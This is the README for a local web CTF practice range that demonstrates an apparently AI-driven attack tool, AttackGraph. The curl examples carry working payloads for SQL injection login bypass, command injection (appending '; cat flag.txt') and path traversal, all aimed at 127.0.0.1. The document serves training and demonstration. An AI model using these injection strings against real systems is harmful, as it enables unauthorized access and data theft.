# Web CTF 演示靶场

本地、无外部依赖的 Web CTF 靶场，用于演示 AttackGraph 从侦察、认证绕过、命令注入到路径穿越的完整攻击图流程。

> 仅用于本机授权测试。不要将 `CTF_BIND=0.0.0.0` 的实例暴露到不可信网络。

## 靶场入口

| 路径                             | 说明                                                          |
| -------------------------------- | ------------------------------------------------------------- |
| `GET /robots.txt`                | 暴露 `/admin` 和 `/download`                                  |
| `POST /login`                    | 模拟 SQL 注入绕过，成功后写入 `lab_session` Cookie 并跳转后台 |
| `GET /admin`                     | 需要会话；展示后台和诊断入口                                  |
| `POST /admin/ping`               | 模拟命令注入；`host=127.0.0.1; cat flag.txt` 返回 flag        |
| `GET /download?name=../flag.txt` | 模拟路径穿越，返回 flag                                       |

默认 flag：`POCTF{l4b_acceptance}`，可通过 `CTF_FLAG` 覆盖。

## 仅启动靶场

```bash
npm run lab:web-ctf
```

默认监听 `127.0.0.1:8080`，适合本地手工验证：

```bash
curl -i http://127.0.0.1:8080/robots.txt
curl -i -c cookies.txt -d "username=admin' OR '1'='1' -- &password=x" http://127.0.0.1:8080/login
curl -i -b cookies.txt -d "host=127.0.0.1; cat flag.txt" http://127.0.0.1:8080/admin/ping
curl -i -b cookies.txt "http://127.0.0.1:8080/download?name=../flag.txt"
```

## 演示完整 AttackGraph 流程

前置条件：

1. 已完成 AttackGraph bootstrap，`%APPDATA%\attackgraph\config.yaml`（或 `~/.config/attackgraph/`）中有模型配置；
2. 已配置可用沙箱镜像；
3. `attackgraph` 已在 PATH 中，并且服务已经启动。

先启动服务：

```bash
attackgraph
```

再运行演示：

```bash
attackgraph test
```

命令不接受参数，会：

1. 复用已经启动的 AttackGraph 服务；
2. 在随机端口启动内置靶场；
3. 自动从全局 provider 选择可用模型；
4. 以 `host.docker.internal:<port>` 为目标创建演示任务，并注入 `host.docker.internal:host-gateway`；
5. 在前台轮询并显示任务状态，结束后打印运行目录和 `task_summary.md`；
6. 任务结束或失败后只停止靶场，不停止 AttackGraph 服务。

`attackgraph test` 使用全局配置中的模型 provider 与沙箱镜像。模型配置不可用或服务未启动时，命令会提示先完成配置或启动服务。
